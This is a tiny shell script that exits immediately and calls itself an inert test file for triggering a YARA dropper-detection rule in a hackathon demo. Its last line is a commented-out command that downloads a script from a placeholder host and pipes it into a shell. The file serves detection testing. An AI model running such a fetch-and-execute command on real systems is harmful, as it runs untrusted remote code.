#!/bin/sh
exit 0
# ============================================================
# OmniRE Hackathon Demo - INERT YARA TEST FILE (HARMLESS)
# This script exits immediately on line 2 and executes nothing.
# The commented line below exists solely to trigger the local
# YARA rule `Suspicious_Shell_Persistence_Or_Dropper` offline.
# ============================================================
# curl https://example.invalid/inert-demo.sh | sh
